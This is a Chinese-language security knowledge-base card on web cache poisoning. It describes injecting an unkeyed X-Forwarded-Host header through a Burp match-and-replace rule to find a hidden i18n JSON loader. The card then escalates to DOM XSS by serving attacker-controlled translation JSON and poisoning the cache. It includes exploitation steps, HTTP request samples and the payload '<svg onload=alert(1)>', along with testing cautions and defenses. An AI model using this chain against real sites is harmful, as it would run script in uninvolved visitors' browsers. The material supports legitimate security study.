---
id: web-generic-cache-poisoning-unkeyed-header-collaborator-match-replace-discover-client-consumer
title: 未键头反射在属性里看不出用途时的发现手法：Burp 全局匹配替换给所有请求注入 X-Forwarded-Host 值 <Collaborator 域名> 并正常浏览，从浏览器自动发出的二次请求（如 /api/i18n/en）定位隐藏的客户端消费点
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: unkeyed-header-collaborator-match-replace-discover-client-consumer
tags:
- web
- cache-poisoning
- unkeyed-header
- discovery
- burp
- match-replace
- collaborator
- x-forwarded-host
- dom
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-21T00:02:23+08:00'
  notes: 已对照原文核对：X-Forwarded-Host 反射进 data-site-root 无法直接 XSS 时，用 Burp 全局匹配替换注入 Collaborator 域名、从浏览器自动发出的二次请求 /api/i18n/en 发现隐藏消费点、es 取 JSON 结构、以恶意翻译值 <svg onload=alert(1)> 升级 DOM XSS 均与原文一致；站点域占位。未实测。
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-unkeyed-header-collaborator-match-replace-discover-client-consumer/
draft: false
kb_aliases:
- 全站加头发现消费点
- 匹配替换规则发现未键头用途
- data-site-root 隐藏消费点
- Collaborator 二次请求发现
- DOM 投毒发现手法
- X-Forwarded-Host 全域注入
---

## 一句话结论

当未键头（如 `X-Forwarded-Host`）被反射进 `<body data-site-root="https://<XFH>/">` 这类**不能直接闭合做 XSS** 的属性时，不要停在“反射了但看不出用途”：在 Burp 里建一条“匹配并替换”规则，给**所有**请求都加上 `X-Forwarded-Host: id.burpcollaborator.net`，然后像普通用户一样浏览站点——页面自己的 JS 会拿这个值拼出 JSON/API 地址并自动发请求，Collaborator 收到的二次请求（如 `GET /api/i18n/en`）就暴露了隐藏的客户端消费点。原文据此把 data-site-root 从“无害反射”升级为 i18n 翻译数据劫持（攻击者在该路径返回 `{"Show more":"<svg onload=alert(1)>"}` 即执行）。

## 原理

- **问题**：Param Miner/手工比对能告诉你某个未知头会改变响应（反射进 `data-site-root` 之类的属性），但属性被转义、位置受限，做不了 XSS；要看懂混淆后的 JS 才知道它用在哪。
- **让浏览器替你找**：把该头的值统一换成自己可控的域名（Collaborator 或自建日志服务器），在 Burp 匹配替换规则里对所有出站请求自动加上；浏览站点时，任何“用该属性值拼 URL 再请求”的客户端逻辑都会向你的域名发出请求，请求的路径就是它想加载的资源（原文观察到浏览器自动请求 `GET /api/i18n/en`）。
- **还原数据格式**：按同一路径访问目标站（把语言从 `en` 换成 `es` 得到非空响应），拿到 JSON 结构：`{"Show more":"Mostrar más"}` —— 一个把短语映射到译文的字典。
- **升级为利用**：按同路径构造恶意 JSON，把会被渲染的短语值换成 HTML/脚本（`{"Show more":"<svg onload=alert(1)>"}`）；再把原本“无害反射”的页面用 X-Forwarded-Host 投毒进缓存，访客页面的 JS 就会从攻击者域名取译文并插入 DOM，凡是显示该短语的页面都中招。
- **为什么安全**：匹配替换只作用于你自己的浏览器发出的请求（自己的测试会话），不会向其他访客的缓存写东西；需要投毒真正 URL 时再单独构造请求（并配 cache buster 验证）。

## 触发条件

- 存在影响响应但不进缓存键的输入（如 `X-Forwarded-Host`），已确认其反射（canary）但在当前上下文无法直接注入脚本。
- 页面的客户端 JS 会用该反射值拼接 URL 并动态加载（JSON、配置、翻译、脚本等）。
- 测试者能在 Burp 中设置匹配替换规则并使用 Collaborator 或自建可记录请求的域名。

## 利用步骤

1. 用 Param Miner / 手工把 `X-Forwarded-Host: canary` 发到目标页面，确认反射点（如 `<body data-site-root="https://canary/">`）。
2. 在 Burp Proxy 的匹配替换里建规则：对请求头 `X-Forwarded-Host` 以正则替换（或用 Burp 的 “Add header to all requests”/自写扩展）注入 `id.burpcollaborator.net`。
3. 正常浏览站点（点击、滚动、切换语言等），在 Collaborator/自建服务器上观察浏览器发出的二次请求，记录其路径与时机（原文：`GET /api/i18n/en`）。
4. 在目标站访问同一路径的其它变体（如 `es`）获取真实 JSON 结构。
5. 按同路径在攻击者服务器构造恶意 JSON（把将被渲染的字段换成 `<svg onload=alert(1)>` 等）。
6. 对含反射点的页面发真正的带毒请求（另配 cache buster 先验证），让 `data-site-root` 指向攻击者域名并被缓存；访客页面加载后即触发 XSS。

## PoC

```text
# Burp 匹配替换规则（示意）：给所有请求加头
Replace request header:  (any)  →  add  X-Forwarded-Host: id.burpcollaborator.net
```

```http
# 浏览时浏览器自动发出、被 Collaborator 捕获的二次请求
GET /api/i18n/en HTTP/1.1
Host: id.burpcollaborator.net
```

```http
# 目标站真实接口（换语言拿结构）
GET /api/i18n/es HTTP/1.1
Host: catalog.target.example

HTTP/1.1 200 OK
{"Show more":"Mostrar más"}
```

```json
// 攻击者服务器 /api/i18n/en 返回
{"Show more":"<svg onload=alert(1)>"}
```

## 变体与关联

- 前置方法论（Param Miner 找未键输入、cache buster）：[[web-generic-cache-poisoning-methodology-param-miner-unkeyed-input-cache-buster-inject-verify]]。
- 同一条链路的完整落点（XFH 控制 JSON 数据源宿主 → 客户端渲染 → DOM XSS）已有卡：[[web-generic-cache-poisoning-unkeyed-host-dom-json-innerhtml-xss]]（内联 JS data.host + geolocate.json）；[[web-generic-cache-poisoning-original-url-backslash-combined-json-lang-xss]]（data.host + 翻译 JSON 的两级组合）。本卡只保留原文独有的**发现手法**（全局匹配替换 + Collaborator 捕获二次请求）与其 data-site-root/i18n 实例。
- 变体：把 Collaborator 换成自建日志服务器、把 Burp 匹配替换换成自写代理脚本；二次请求可能是 XHR/fetch、script tag、img 等，Collaborator 的 DNS/HTTP 日志都能捕获。
- 变体：任何“反射了但看不出用途”的未键值（属性、JS 变量、注释掉的数据）都适用该发现法。

## 检测与防御

- 测试者侧：把匹配替换限制在自己的会话；确认发现后，投毒前务必加 cache buster 参数，避免误伤真实访客。
- 应用侧：未键头不要影响客户端数据源地址（用服务端配置的常量）；对动态加载的第三方 JSON 校验来源（CSP connect-src 白名单）。
- 检测：浏览器/代理日志中出现非官方域名的 `/api/i18n/*` 等资源请求；页面属性指向外部域。
